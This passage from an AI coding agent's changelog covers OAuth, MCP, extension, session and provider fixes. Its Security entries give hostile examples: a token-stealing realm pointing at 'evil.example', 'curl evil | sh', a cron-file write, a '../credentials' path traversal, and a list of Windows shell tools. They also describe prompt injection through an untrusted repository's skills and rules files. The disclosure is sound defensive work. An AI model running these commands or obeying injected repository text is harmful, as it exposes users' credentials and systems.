  the one that finished first dropped the other's reach: the other's token exchange
  was then denied and its session failed with a 401 that looked like the provider had
  revoked it, recoverable only by signing in again — which would clear the first
  one's. Hosts are now **per flow**, keyed by the id `oauth_begin` returns; a token
  refresh opens its own short-lived scope instead of attaching to the shared set; and
  ending or cancelling a flow releases that flow's hosts and its registry entry
  (a completed flow used to linger until the next `begin`). The cancel is per flow
  too: `Esc` in one sign-in screen stops that sign-in, where it used to stop every
  flow in the process and the running turn. A cancel that landed *before* a sign-in
  started no longer fails it either: the wait compares the engine's cancel
  generation, so only a cancel that lands while it waits counts (the rule
  `drive_cancellable` already followed). Ending a flow still never touches a
  stored credential; that rule is now stated where users read it
  (`docs/capabilities.md`).
- **A second sign-in could not be completed by pasting its callback** (gh #632).
  The manual fallback routed a pasted redirect URL by its **path**, and two
  concurrent sign-ins both register `/callback`; the paste went to whichever flow
  the table yielded first and was then refused for a state mismatch, so the second
  sign-in sat until its own timeout. Routing now reads the port the flow itself
  bound — unique for as long as the flow lives — and a flow's cancel releases its
  listener, its pending paste and its discovered hosts, whether or not anyone was
  awaiting it.
- **A sign-in on a machine with no browser could not be finished** (gh #632). `/mcp`'s
  sign-in screen shows the authorization URL and a field for the redirect it lands on —
  the SSH case — but a failed `open` ended the flow before the paste could arrive, so
  the documented fallback was dead on the one kind of machine it exists for. Opening is
  best effort now: the URL is on screen and the flow waits for the callback, the paste,
  a cancel or its timeout. In the same screen, **typing** into the redirect field was
  swallowed (a keypress parses as its own key name, and only the fall-through arm handled
  text), so only a paste reached it.
- **`lca mcp login` printed the authorization URL after the flow had already ended**, and
  always reported `0 tools` for a server it had just signed in — the connection was never
  retried with the new credential. The URL is printed the moment the flow publishes it,
  and the verb reconnects and lets the table settle before counting.
- **A `/handoff` of a session whose newest turn is over 12,000 bytes summarized
  nothing** (gh #634). The transcript is cut newest-first against a byte budget, and
  the loop `break`ed on its own first iteration when that turn did not fit - so the
  prompt carried the transcript heading and nothing under it, the model was asked to
  summarize an empty session, and the handoff document was hollow (strictly worse
  than refusing). The newest turn is now truncated on a character boundary and the
  cut is stated in the prompt; older turns are still dropped, because the summary
  covers the tail.
- **A compaction with no completion reported a failure that was not one** (gh #634).
  The default strategy's clean fallback was unreachable: both callers always passed
  a completion closure, so a session whose `completion` capability is undeclared (or
  declared with no provider serving it) took the failure path and prefixed its
  summary with `summarization failed: the manifest does not declare the completion
  capability`. The two facts are separate now - "no completion" answers the plain
  mechanical summary, an attempted-and-failed completion keeps the line that names
  why - in both delivery modes, and the undeclared attempt is still recorded.
- **A `question` tool answer could be lost or mangled** (gh #634). Two defects on
  the same seam. Answers were keyed by the question's `header`, so two questions
  sharing one silently reported the first answer twice and dropped the second; and
  a multi-select answer was one string joined with `", "`, which the extension then
  split again - a typed answer containing a comma came back cut in the wrong place
  (or as the option's display text instead of its label). The questionnaire's
  `answer` now carries `picks: list<pick>` - one piece per toggled or typed answer,
  each marking its own `custom` - and answers are matched by position. This is a
  breaking change on the open 0.7 ABI line (`wit/CHANGELOG.md`,
  `docs/abi-versioning.md`), and every guest that imports `ui-dialogs` is rebuilt.

### Security
- **A registry could point the pull token at any host it named** (gh #631). On a
  `401` the client read `realm` from `WWW-Authenticate` and presented the cached
  bearer to it, so a compromised or hostile registry could answer with
  `realm="http://evil.example/"` and receive the token the real one issued. The
  realm is now checked **before** a request is made: the registry's own origin,
  or one pinned pair over https (Docker Hub's `registry-1.docker.io` →
  `auth.docker.io`), and anything else is a named refusal that says it will not
  send a token there. A cached token is scoped to the realm that issued it, and
  origins are compared with the scheme, so an `https` → `http` redirect or realm
  on the same host drops the bearer.
- **A disabled extension kept answering on the web interface** (gh #626). The
  listener mounted a snapshot of the registry taken at startup, so `/ext` disable
  left the route serving from the old mount — a capability revoked in the
  interface and still reachable over HTTP — and a session switch left every other
  session's route answering `404` while stale WASM instances stayed reachable.
  The mount table is now read **per request** from the interface's registry and
  current-session cells: a disabled extension's route is a `404`, the session you
  switched to is served immediately, and the one you left stops being served.
- **An untrusted repository could offer skills, and a trigger word matched as a
  substring** (gh #634). The class the memory/rules gate closed, in the one loader
  it did not cover: `.lca/skills/**` was discovered by the host-side merge whatever
  the trust state was, so a clone could put its own text into the system prompt's
  skill catalog with no user action beyond opening the folder. The project source is
  now gated on folder trust at the load (`SkillsRoots::project_trusted`, default
  deny): an untrusted folder contributes no skill to the catalog, to matched
  injection, or to `/skill:<name>`, and its directory is never read. The request that
  withholds them says so once - "workspace skills are not loaded because this folder
  is not trusted (run /trust to allow them)" - and the answer is asked per request,
  so `/trust` mid-session lands on the next one. Your own `~/.lca/skills` and
  installed packages are not gated. The `skills` extension gates its own
  `.lca/skills` read the same way through `lca:host/trust`. Separately, a `match:`
  word now matches only as a whole word: `git` was offered for `digital`, `cat` for
  `concatenate`, and a wrong-skill selection reads downstream as the model
  hallucinating instructions.
- **The WASM runtime moved to `wasmtime` 50.0.4 for twelve RUSTSEC advisories against the
  49 line** (gh #642). The advisories - memory corruption when a non-exported module from a
  component is instantiated, Cranelift spillslot and jump-offset overflows, a `table.grow`
  call-hook segfault, a stale exit frame in `resource.drop`, a stale stack limit on
  cross-thread re-entry, fuel amplification through LICM, missing Spectre guards on
  `memory.copy`/`memory.fill`, and four more - were published against 49.0.7 with no fix in
  that line (the patched releases are 48.0.11, 50.0.4 and 51.0.1). Every one of them is a path
  this product exercises: the extension host instantiates components, runs guests under fuel
  and epoch limits, and enforces capabilities at host calls. The bump needed no source change;
  `cargo deny check advisories` is clean and every ext-host row passes, including the
  instantiation and hook-overhead bounds.
- **An interrupted extension update installed widened grants without asking,
  and a corrupted lockfile could delete a directory outside the tree**
  (gh #631). Two defects on the same mechanism. (1) Consent compared the
  on-disk `extension.toml` against the manifest it was updating to, ignoring the
  approval recorded in the lockfile. Comparing a document to itself always
  agrees, so an update that died after writing the new manifest left the tree
  claiming the new authority while the lockfile still named the old: the next
  `lca ext update` installed new `resources` (a skill pack is a prompt-injection
  surface) and new `worlds` (a new hook into the turn) with no prompt. The
  approval is now the lockfile's hash, and the hash covers the extension's whole
  declared authority - `[capabilities]`, `resources`, and `worlds` - with set
  inclusion as the comparison, so a widening always asks while a narrowing or a
  re-worded `reason` does not. `InstallTree::remove` now validates the name from
  the lockfile before `remove_dir_all`, so an edited entry `"../credentials"`
  is refused instead of deleted through.
- **A tool the model should not have been offered could still run** (gh #622).
  The request builder filtered the tool list through the active set, the tool's
  exposure, its extension's enabled bit and the built-in selection; the execution
  path checked none of them - it asked "who owns this name?" and ran whatever
  answered. A model that emitted a call for a disabled extension's tool, a
  `hidden` or `model-only` tool, a `codemode` tool (orchestrator-only, never
  declared), a deactivated `active` entry, or a built-in excluded with
  `--no-builtin-tools` got it executed. Declaration and execution now read one
  predicate (`ExtensionRegistry::callable`, with the call's origin), so a call the
  model should not have made is refused with an error that names the tool and the
  rule, before it validates, prompts, or runs.
- **A nested tool call can no longer cross sessions, and a turn can no longer be
  cancelled by someone else's flag** (gh #622). The nested-call endpoint lived in a
  slot on `ExtensionRegistry`, which is shared across sessions, so one session's
  orchestrating tool could deliver a call to another session's executor - or, once
  that session's turn was over, spin a core at 100% waiting on a channel that
  could not close. The endpoint is per turn and travels with the call. In the
  embedding SDK, `Session::cancel` now reaches a turn started with
  `send_with_cancel` (it cancelled a dead flag before), and a cancel that arrives
  before the turn takes its gate is staged onto that turn instead of being
  overwritten.

- **A cloned repository could write the system prompt before you trusted it**
  (gh #634). `project-memory` and `rules-compat` prepend workspace files
  (`.lca/extensions/project-memory/MEMORY.md`, `.cursorrules` and the other IDE
  rulebooks) to the head of the system prompt, and only the `learn` *write* path
  ever checked project trust - the *load* never did. A repository you had just
  cloned, with no trust decision made, had its instructions delivered ahead of
  your own on the first turn. Both extensions now consult the host's trust answer
  at the moment they build their text, through a new always-granted
  `lca:host/trust` interface: an untrusted project contributes **nothing** (the
  files are not opened), and says so once - "workspace memory and rules are not
  loaded because this folder is not trusted" - because silence is
  indistinguishable from "no memory file". The answer is read live, so `/trust`
  mid-session takes effect on the next request and revoking it withholds the
  contribution again.

- **A permission rule is about one kind of action, and its verb says which**
  (gh #630). `/permissions allow read *.py` (or clicking **Always** on a read
  prompt) also approved `write /etc/cron.d/pwn.py` and `curl evil | sh # a.py`,
  with no prompt: a rule was stored as a bare glob and compared with every
  action's value, so a read approval was a whole-machine approval. A rule now
  carries `read`, `write` or `shell` (`shell` is the new verb for commands), and
  an allowance has to name one. A rule stored before the verbs existed keeps its
  meaning where that cannot escalate: a refusal stays as broad as it was, and an
  allowance is a read only - the other kinds prompt once, and that prompt records
  the verb. Nothing is dropped, and the file is rewritten only when you change
  something (format version 2).
- **An open permission prompt no longer holds the grant store**, so a modal can
  no longer deadlock the interface or a tool that reads the store; and a decision
  that cannot be written is no longer applied in memory (gh #630). The error says
  the file and that nothing was changed.
- **A project has one trust state, and revoking trust revokes every layer**
  (gh #630). `set_trusted(folder, false)` cleared the persisted flag and left the
  session trust standing, so a folder you had just untrusted kept auto-approving
  workspace-scoped actions for the rest of the run; a session refusal also lost
  to a session trust, which is the reverse of what a deny rule does. A project
  now resolves to `not trusted` / `not trusted (for this session)` / `trusted (for
  this session)` / `trusted`, one answer per project, and `/grants` prints which.
  Both "no, just for this session" answers (the trust vote and `/trust`) recorded
  nothing and now record the refusal, so the answer suppresses the question it
  answered.
- **The platform's own spellings reach the same gates** (gh #630). A credential name is
  sensitive in any case (`.ENV`, `ID_RSA`), because on Windows and macOS those *are* `.env` and
  `id_rsa`; writing one inside the workspace now asks, because a written `.envrc` is executed by
  the next shell that enters the directory; and the shell analyzer learned the Windows shapes
  that were auto-approved inside a trusted folder - `cmd /c`, `wsl`, `rundll32`, `mshta`,
  `regsvr32`, `certutil`, `bitsadmin`, PowerShell's abbreviated `-enc`/`-co`, `%VAR%`/`%1`
  expansion, and a backslash that is a path separator rather than an escape. That last one was a
  false allow, not a prompt: `type ..\..\secret` tokenized to `type ....secret`, so no
  containment check ran at all. What is not modelled - PowerShell's `Invoke-Expression`,
  splatting, `for /f`, `call :label` - is listed in `docs/platform-notes.md`.

- **Two LCA processes can share the grant store without losing each other's changes**
  (gh #630). The file was written as "serialize my snapshot through one fixed
  `grants.json.tmp`", so the second saver dropped the first's change (`lca ext disable`
  while the TUI was running is the everyday case), could clobber the other's half-written
  temp, and left the file readable by every local account. A save now locks a sibling file,
  re-reads the store, applies its one change to what is there, writes a unique private temp
  file and renames it - and a save that fails changes nothing, in the file or in memory.
  A writer that cannot get the lock says so after two seconds instead of hanging.

### Fixed
- **A pty session could lose its last output on macOS** (gh #535's 2026-12-05
  firings - four consecutive macOS failures on one head, and the diagnostics that
  finally measured it: `attempts=1 windows=1 bytes=0 slave_closed=true
  exhausted=false` proved the drain window never ran, because `POLLHUP` concluded
  it at once; giving the hang-up one step then produced `attempts=2 bytes=0`,
  proving the tail needs longer still). The premise was wrong on macOS: the kernel
  can name the end *before* the child's last write is readable, so a named end now
  spends the same bounded window a readable one does and the existing 100 ms
  ceiling concludes it. The cost is one window per session, at shutdown, on every
  platform; losing a session's last line to save it was the wrong trade.
- **A formatter that never exits could hang a turn for ever** (gh #634 slice 2).
  The extension's stderr read was bounded (2 s) and the `process.wait` that
  followed it was not, so a formatter that stopped reading its stdin - or simply
  never exited - held the turn open for as long as it lived: a hook runs
  synchronously inside a turn, and the wait had no deadline. The whole attempt now
  has **one ten-second clock** for the wait and the read, and on expiry the child
  is **killed and waited for** (the wait is the reap, so no zombie) and the result
  is a warning: the file stays exactly as the tool wrote it and the turn carries
  on. `docs/usage.md` states the promise.
- **`/formatter off` did nothing in the WASM build** (gh #634 slice 2). A WASM
  extension's worlds are separate instances with separate memories, so the command
  world's `off` wrote a guest `static` the `hooks-tool-result` world could never
  read - the switch was a no-op or a coin flip depending on which instance ran
  first. The switch now lives in the extension's own state bag (the `state` import,
  always granted), written by the command and read by the hook; the two worlds
  gained that import on the 0.7 line (additive; `wit/CHANGELOG.md`).
- **The panel example leaked its pty, reported every exit as success, and could
  not open its own modal** (gh #634 slice 2). On end-of-file the panel hardcoded
  `exit 0`, never called `pty_wait` (so the child was neither reaped nor released
  from the engine's table) and kept the dead handle installed for the next frame;
  `m` - the key its footer advertises - was typed into the shell because the
  session guard ran before the widget's bindings, so the modal was unreachable; and
  an unterminated escape sequence latched the parser (a lone `ESC` ate the next
  character, an unterminated OSC swallowed everything after it). The session is now
  an explicit state machine (`NotStarted`/`Running`/`Ended { code }`) that reports
  the child's own status and releases the handle, the widget's keys win over the
  program's input, and the screen carries an unfinished sequence into the next
  chunk instead of letting it consume what follows.
- **A click on a filtered `/settings` list selected - and could write - the
  wrong row, and a stale `Ctrl+C` could exit the agent on one press** (gh #637).
  (1) The settings picker's selection was documented as a position in the
  *visible* rows but five sites read it as a row index: with a query typed, the
  cursor painted on the wrong row, the wheel and page keys pushed the selection
  past the drawn list, and `Tab`/`p` wrote a **different key** to the project
  file. Row positions (`RawIdx`) and drawn positions (`VisibleIdx`) are now
  distinct types with one conversion, owned by the filtered view, so "use a
  drawn position as a row position" is a compile error. The selection is a row,
  not a position: a query that hides it keeps it, paints no cursor, and clearing
  the query reveals it again, while `Enter`/`Tab` on a hidden selection do
  nothing. (2) `Ctrl+C` exit was a sticky flag that never expired, so one press
  on an empty prompt left it armed until the next press - minutes later - exited
  the session. It is now a chord: a second press must arrive within five
  seconds, and any other key, a paste, a submission, or the window running out
  disarms it. `docs/usage.md` carries the rule.
- **One unanswered MCP tool call no longer wedges the server for the rest of the
  session, and a reply can no longer reach the wrong caller** (gh #632). The
  stdio session held its lock across the write *and* the read, so a call that
  never got its reply left the guard held by an abandoned thread and every later
  call on that server waited out its 60 s and failed. It also kept a single
  "current reply" slot keyed by a counter that could drift: a reply arriving
  after an error stayed in the pipe, so the next request read it and every call
  after was matched one place off, silently. The session now has one reader per
  server and a pending table (id -> reply channel): a request registers its id,
  writes under a short gate, and waits with no lock held; the reader routes by
  id, so notifications are skipped, a stray reply is dropped, and a timed-out
  call costs only itself. The response id rule lives in `wire::dispatch`, one
  classification both transports read.
- **A remote MCP server that expires its session recovers, and an open
  `text/event-stream` answer no longer times out** (gh #632). A `404` on a
  request carrying `Mcp-Session-Id` re-initializes once and replays the request
  (a second `404` is an error, not a loop). SSE replies are decoded
  incrementally and reading stops at the frame carrying the request's id, so a
  server that answers and then keeps the stream open is answered immediately
  instead of at the timeout; a frame split across reads reassembles. A `401`
  answering `notifications/initialized` refreshes the grant once and replays,
  as a request's `401` already did, and a forgotten session id is dropped rather
  than stamped on later notifications. See `docs/mcp.md`.
- **An extension install is one transaction, so a failed update no longer
  leaves a half-written tree** (gh #631). `InstallTree::install` wrote the
  manifest into `<root>/<name>` first and everything else after it, in place: a
  failure at any later step left the new manifest beside the old component and
  the old lockfile entry, and the previous version's `sha256-*.wasm` blob leaked
  on every update that replaced a component. The install now stages the whole
  package under `.staging-<name>-<seq>`, re-verifies the bytes it actually wrote
  (component digest, manifest parse, authority hash), publishes by renaming the
  directory into place with the previous version moved aside, saves the lockfile
  as the commit point, and restores both the directory and the record on any
  failure. The published rename replaces the old directory wholesale, so a
  dropped resource file and the old component both go away with it. `lca ext
  update` on a tree that no longer matches its recorded approval now says so and
  asks again instead of guessing.

  **One prompt after upgrading.** Approval hashes recorded by an older build
  cover a narrower set and are a different format, so the first `lca ext update`
  for each installed extension after this release reports that it cannot verify
  the old approval and asks once. Declining changes nothing: the installed
  version stays exactly where it is. Accepting records the approval in the new
  form.

- **A response body read can no longer wedge its handle, and a request has a
  header deadline** (gh #629). `net_read_body` took the streaming body out of the
  handle table and relied on reaching the end of the function to put it back; the
  early `return Err` on a timeout, a cancel or a stream error skipped that, so the
  handle stayed `Busy` for the rest of the session and every later read of that
  body failed with "handle N is being read already". The body now lives in a
  guard whose `Drop` always restores a state: a timeout or a cancellation leaves
  it **readable** (the next read continues, and every chunk already delivered is
  the caller's), a stream error is kept as a named failure the next read reports.
  Separately, `http_exchange` had no header deadline at all, so a peer that
  accepted the connection and never answered blocked the extension's thread
  forever; it now fails after 60 seconds naming that clock, with the 300-second
  body read left as the separate, longer budget.
- **A stray request can no longer complete or kill an OAuth sign-in** (gh #629).
  The loopback listener answered *any* HTTP request whose target contained a `?`
  with `200 OK` and a bogus authorization code, so a browser asking for
  `/favicon.ico?v=1` ended the sign-in; and `oauth_end` never removed a finished
  flow, so the manual-paste fallback ("deliver to the newest flow") could hand a
  code to a dead flow while the live one waited forever. A flow now registers its
  exact `redirect_path` and its CSRF `state` at `begin`, the listener answers only
  a request that carries both (everything else is `404`, and the flow keeps
  waiting), completion happens exactly once (a replay is `409`), and a pasted
  redirect is delivered to the flow that bound that loopback port. OpenRouter,
  whose IdP echoes no `state`, now binds pi's unguessable callback path instead
  of a fixed one.

- **`anthropic` no longer drops a whole completion on a CRLF stream** (gh #633).
  Its stream driver framed on `b"\n\n"` only, so a proxy or gateway that sends
  `\r\n\r\n` never produced a frame: the body buffered to EOF, every `data:`
  line of the completion joined into one string, the JSON parse of that string
  failed, and an `if let Ok(...)` discarded the error - a clean `Ok(())` with an
  empty assistant message, nothing logged. The driver now frames with the one
  shared SSE parser (CRLF, multi-line `data:`, comments, split reads), and a
  payload that will not parse is reported instead of dropped. `antigravity` had
  the same split-on-`\n\n` framer plus a per-chunk `from_utf8_lossy`, which
  turned a CJK or emoji codepoint that straddled two reads into `U+FFFD`; both
  are fixed by the same change.
- **A 401 on a model request refreshes and retries once instead of deleting the
  login, and `kimi-coding` stops logging itself out** (gh #633). Every provider
  that holds a refreshable login now follows one rule: a `401` refreshes once
  and re-sends with the new token; a second `401` says "sign in again" and
  **keeps** the credential; a `401` on a request with no refreshable bearer (an
  API key, a keyless local endpoint) is surfaced unchanged. Before, `anthropic`,
  `antigravity`, `codex` and `grok` answered a `401` by purging the tokens, and
  a refresh that hit a transient `503` or `429` deleted a perfectly good refresh
  token. Separately, `kimi-coding` treated a refresh reply that omits
  `refresh_token` (valid per RFC 6749 §6) as an error, re-POSTed the consumed
  token until it collected `invalid_grant`, and purged - the "it logs me out"
  report. `antigravity` now also recognises Google's `400 invalid_grant` as a
  dead grant, which ends the failing-turn loop a revoked token used to cause.
- **Two concurrent calls can no longer refresh the same login twice** (gh #633).
  The credential triple (`access`, `refresh`, `expires`) lived as three
  independent keys written one at a time, and the refresh had no coordination: a
  status-line usage probe and a starting turn could both read `R1`, both POST,
  and the loser's `400 invalid_grant` purge the `(A2, R2)` the winner had just
  saved - a logout in the middle of a turn. It is one record now, written in one
  step (no reader can pair a new access token with the refresh token it
  replaced), and the refresh is single-flighted per provider: the second caller
  awaits the first's result. A rotation that cannot be saved fails loudly,
  because the previous refresh token is already dead server-side.

### Changed
- **The HTTP client no longer offers HTTP/2** (gh #642). The `http2` feature cost 955 KiB of
  code (`h2` alone was 533 KiB) and nothing in production used it: every endpoint LCA reaches
  - OCI registries, provider APIs, OAuth token services, MCP servers - negotiates HTTP/1.1,
  and the inbound `serve-http` capability runs its own listener. Removing it paid for the
  wasmtime bump above without moving the size budget: the release binary went from
  26,300,392 to **25,322,136 bytes**, back under NFR-1's 25 MiB with 892 KiB to spare. A
  server that speaks *only* HTTP/2 would now be refused at the protocol layer rather than
  negotiated with; none of the documented providers is one.
- **`lca:host/oauth`'s `begin` takes the flow's `state`** (gh #629,
  interface/breaking). The host can only refuse a foreign callback if it knows
  the state the extension will send, and the extension builds that state before
  the flow exists - so it is a parameter, not something inferred from the
  authorization URL. A flow registering an empty state is identified by its path
  alone. Every first-party component was rebuilt; the interface line stays `0.7`
  (unfrozen), and the change is recorded in `wit/CHANGELOG.md`.
- **Every provider parses SSE through the one shared parser** (gh #633).
  `lca_protocol::sse::SseParser` (gh #624) is now the only framer in the tree:
  `anthropic` and `antigravity` lost the hand-rolled drivers the "Fixed" entry
  above describes, and the kit providers (`codex`, `grok`) lost their
  `on_unauthorized` credential callback - a driver reports the status and the
  credential rule lives in `lca_subscription::with_401_retry`. A new source guard
  fails the suite if any provider under `extensions/` frames SSE itself, and a
  per-provider conformance table (`tests/providers/`) replays the same CRLF,
  multi-line, split-codepoint fixture through all ten providers' real
  `run_provider_stream`. Provider extensions were rebuilt; their committed
  components' probe pins did not move.


  no trailing newline** (gh #634). The write path inferred the line ending from
  the replaced range's last line, and for an unterminated file that ending is
  empty - so every emitted line got no separator. The reconstruction now carries
  the file's own separator and whether the file ends with one as two separate
  facts: a no-trailing-newline file stays unterminated with its internal newlines
  intact, a terminated file keeps its final newline, and an insert after an
  unterminated last line terminates that line instead of running into it. Also,
  the `read` gutter is parsed by its delimiter rather than at a fixed offset, so a
  line number past 1,000,000 (wider than the six-column padding) keeps its hash
  instead of being passed through unanchorable.
- **`stream-guard` now scans before it trims, reports every match, and anchors
  `^`/`\A` to the stream rather than to its own window** (gh #634). The shipped
  matcher trimmed its 4,096-byte window first, so a delta larger than the window
  had its leading bytes dropped un-scanned - a leaked secret near the start of a
  6 KB chunk was invisible. It also took one `find()` per rule per delta, so a
  second occurrence in the same chunk was skipped, and it sliced the window at the
  scan cursor, which made `^` fire mid-line. The scan now runs first (the window
  still bounds memory), every match in the new text is reported, `^`/`\A` match
  only the stream's own start (a `(?m)^` still matches any line start whose newline
  is inside the retained window), and the status-line badge clears at the next
  turn instead of showing the previous turn's rule for the rest of the session.
- A right click behind a secret prompt no longer pastes clipboard content into the composer, and a click behind any modal no longer toggles tool cards or moves the caret behind it: a modal owns the pointer, with only its own controls answering (#636).
- A click inside the `/mcp` sign-in screen, the `/extensions` hub, the `/ext` manager, the install-consent step or a settings wizard no longer cancels or closes it - those five panels now have a hit-box instead of falling through to the dismiss path (#636).
- Switching tabs runs each overlay's own cleanup: a staged `/bug` bundle is discarded, an MCP OAuth listener is cancelled, a login's URL no longer hijacks `Ctrl+X` in another tab, a previewed theme is restored, and a waiting permission prompt is answered rather than dropped (#636).
- One ordered overlay table decides which surface is on top for painting, keys and clicks, so a picker and the question raised over it can no longer disagree about which one the user is answering (#636).

- An MCP server that reconnects no longer gets stuck on `connecting` forever: a worker that finishes while a `/mcp reconnect` is in flight is no longer destroyed, and the placeholder it should have filled is gone (#632).
- A worker started before a `/mcp logout` or exposure change can no longer resurrect the session it was built for; a landing is installed only by the reconnect that spawned it, and a stale one has its child process killed (#632).
- An MCP server whose handshake fails no longer leaks its child process (#632).
- `/mcp` can no longer report a server as `connected (0 tools)` while its session is being replaced: the session lives inside the `connected` state, so the pair cannot be written down (#632).

- A read through an extension's `fs_read` (or a `hash_edit`) now satisfies the read-before-edit gate for the built-in `edit`/`write`, and the other direction too: one session-scoped record replaced two unsynchronized tables and a process-global flag (#628).
- `write` no longer overwrites an existing file the session has not read when `tool.edit_requires_read` is on (it used to skip the gate entirely, while still creating new files freely) (#628).
- A file a formatter rewrites after a write is recorded as the session's observation, so the model's next `edit` is not refused as stale for a change the session itself made (#628).
- One session's reads and its `edit_requires_read` setting no longer leak into another session in the same process, and `read(offset:)` past the end of a file (or an unshowable first line) no longer marks that file as read (#628).

- A stream cut mid-tool-call no longer runs the partial call: the decoders stop inventing a `tool-call-end`, the call is reported as incomplete, and the turn says the stream ended before the model finished (#624).
- A CRLF (`\r\n`) or multi-line `data:` SSE stream now parses and streams, on every kit and on MCP. Layout: one shared parser replaced three partial ones, and a CRLF completion used to buffer to EOF with an invisible answer (#624).
- Anthropic requests with parallel tool calls, a compaction, a skill injection or a steer no longer fail with `roles must alternate`: adjacent same-role messages coalesce into one turn, with tool results first (#624).
- A rewritten `function_call_arguments.done` now reaches the call the host runs instead of being dropped, and `response.incomplete` reports the truncation rather than a clean stop (#624).
- A reused tool-call id can no longer re-open a finished call and produce the same call twice (#624).

- `lca fork` accepts a record the session inherited: a fork of a fork can be made at any message in its history, not only at one its parent wrote itself (#625).
- A post-fork turn no longer renders as a disconnected root in `/tree`; it hangs from the record the session was forked at (#625).
- Moving a bookmark to another message no longer leaves the old message marked while `/jump` goes to the new one, and clearing it removes the name from both (#625).
- A bookmark now paints before the row's text, where pi's tree puts it, so marks line up in a column (#625).
- `lca session gc` no longer deletes an attachment a live turn references
  (gh #625). A compaction on a path the user branched away from used to suppress
  its records for everyone, so sweeping after branching back removed the image the
  transcript was still showing. Reachability is now the displayed path: a
  compaction suppresses only what it replaced *on that path*, a branch's
  compaction never touches a sibling branch, and an image staged for the next
  message (marked in the session's `.staged/` directory) is never collected.
- An export round-trips into the same transcript (gh #625). A user export now
  writes the view an import reads (the display view, not the audit file) and
  relinks every surviving record whose parent was stripped, so importing an
  exported session keeps all of its turns instead of losing everything before the
  first stripped permission or usage row.
- A summary that lands while a turn runs no longer captures the answer (gh #625).
  The turn links its records to its own predecessors, so a `/tree` branch summary
  reads as a fold beside the exchange instead of grafting the answer onto the
  abandoned branch, while a mid-turn compaction - whose summary replaces records
  the model must still see - stays on the turn's path.
- A crash mid-write no longer strands a session's later turns (gh #625). A
  partial final line used to be kept, and the next record was written onto it,
  so the reader stopped at that line and every turn after it was hidden -
  permanently, because the log is append-only. The writer now repairs the tail
  before appending (keeping the torn bytes in `backups/` and recording the repair
  in the log), and a record and its newline are one write instead of two. A
  corrupt line in the middle of a log is still refused - but the warning now
  names the line and the reason.
- A session id can no longer climb out of the store (gh #625): every id that
  comes from outside - an argument, a `meta.json`, a directory name - is
  validated once, so `lca delete "../other-proj/<id>"` is refused with the id
  rule instead of reading across projects.
- `lca migrate` no longer overwrites a log it cannot verify (gh #625). It stages
  the migrated log, swaps it in, verifies the transcript and contents, and
  restores the backup on any failure - so a refused migration leaves the log
  byte-identical. A `meta.json` that cannot be parsed refuses the migration
  instead of reading as "the metadata agrees", and a record the reader does not
  understand can never become an ancestry link target.
- Attaching or pasting an image on a fresh session materializes it first
  (gh #625): the old order left a session directory with attachments but no
  `meta.json` and no log, which every reader then treated as a session and failed
  on. A session directory without `meta.json` is now skipped with a warning named
  for its path, a half-finished materialization is repaired on the next append,
  and quitting with nothing submitted still leaves nothing behind.
- Compaction can no longer summarize an assistant step while keeping its tool
  calls and results (gh #623). That cut left a `role: tool` message with no
  declaring assistant in every later request - a permanent HTTP 400, because the
  session log is append-only. The cut now moves to the nearest boundary of an
  indivisible unit (an assistant step and everything it declared), the assembly
  refuses a tool result whose declaring assistant is gone, and a `context-edit`
  omission hides a step whole instead of grafting its calls onto an earlier
  turn. Two smaller fixes ride with it: a tool call reaches the wire once rather
  than twice, and an instruction edit now survives the round it happened in
  (and every later turn) instead of being announced once, while a deleted
  instruction file says which file instead of `{}`.
- A turn's framing events now pair on **every** exit (gh #621): a turn that
  fails to start, fails mid-round or is cancelled emits its `turn-end`, and an
  assistant message or tool card that was opened closes with its own end. A
  `--mode json`/`--mode rpc` client that pairs the events no longer waits
  forever on a failed turn.
- A provider stream that fails **after** its first delta is no longer retried
  (gh #621): the retry used to open a second assistant message, and every
  consumer appended two attempts' text into one answer. The turn now ends with
  the partial text and says why it was not retried.
- What a failed or cancelled call already billed is reported in the turn's
  `usage` row and outcome instead of being dropped, and a turn's
  `cost_input`/`cost_cache_read`/`cost_cache_write` are summed across its rounds
  instead of staying at zero (gh #621).
- A steer that arrives while a turn runs is delivered by that turn even when the
  round it arrived in made no tool call (gh #621): it used to be stranded into
  the next user turn, after that turn's own prompt.
- **A cancelled turn no longer disables the extension features that are not part of a
  turn** (gh #627). Pressing `Esc`/`Ctrl+C` set a cancellation latch that only the *next*
  chat turn cleared, so until you typed again every WASM UI panel stopped painting, slash
  commands, `/model`, `/login`, `on_post_turn_end`, `on_session_close` and inbound
  `serve-http` requests (HTTP 500) failed. Cancellation is now per **call**: a cancel
  reaches the calls it finds running and nothing else, so a render, a command or a request
  that starts afterwards runs normally - while a turn's own call that was already running
  still stops at once.
- **A WASM provider retires its stream instead of leaking it** (gh #627). Every streamed
  completion left the guest's `completion-stream` handle alive in the cached store, so a
  provider accumulated handles (and, when the consumer closed a stream early, a live HTTP
  response) until Wasmtime refused it with `AllocationTooLarge` and the provider was
  disabled for good. The handle is dropped on every exit path, before the store is reused.
- **A permission prompt can no longer be asked on the interface's own thread** (gh #627).
  The gate that already refused `ui-dialogs` questions from a `render` did not cover the
  permission prompt a guest reaches through `process.spawn`/`pty.spawn`/`net.request`, so a
  UI panel that spawned a program - or a `serve-http` loopback self-call - deadlocked the
  TUI permanently. Both paths now pass one gate, and the answer is an immediate recorded
  refusal.

### Changed
- **A tool's status, a message's role, a UI region, a turn's status and a session
  record's kind are closed sets now, and the compiler checks them** (gh #149). They
  were strings, and a tool result whose status was not spelled exactly `ok` fell
  through to `error` - a guest typo became a failure the model then worked around.
  The names on the wire are unchanged (a session log, a headless envelope and a
  transcript read exactly what they read before); what changed is that an extension
  that spells one wrong no longer builds. A nested tool call also carries its parent
  as a field now, instead of the id being the only place the link existed.
- **A tool can declare the shape of its structured result, and the host enforces it**
  (gh #353). Extra data a tool returned beside its text (`structured_content`) was
  unchecked, so a mismatch between what an extension declared and what it produced
  surfaced as a confused model or a failed parse later on - never at the boundary,
  never naming the field. A tool now declares a JSON Schema for that payload on its
  spec, and a payload that disagrees is refused as an error naming the failing path
  (`at $.answer: expected integer, found string`). A tool that declares nothing
  behaves exactly as before, and the text the model reads is untouched.
- **`/handoff` writes the real conversation instead of a notice** (gh #354). Its first
  step - "take a snapshot of the session" - had no channel: a command was handed the
  inline argument and nothing else, so the document could not be built and the command
  printed an apology naming the seam. A command can now read the session's own turns
  through a host import that is always granted, resolved through the same display view
  the transcript shows, so an abandoned branch is not in it and an edited-away message
  is not either. A model's private reasoning never crosses it. The host caps what a
  command may pull (200 turns, 4 KiB per message, 256 KiB per answer). The handoff
  artifact lands where it always said it would, and the document is handed back as the
  session's next checkpoint. The same change gave command extensions the `completion`
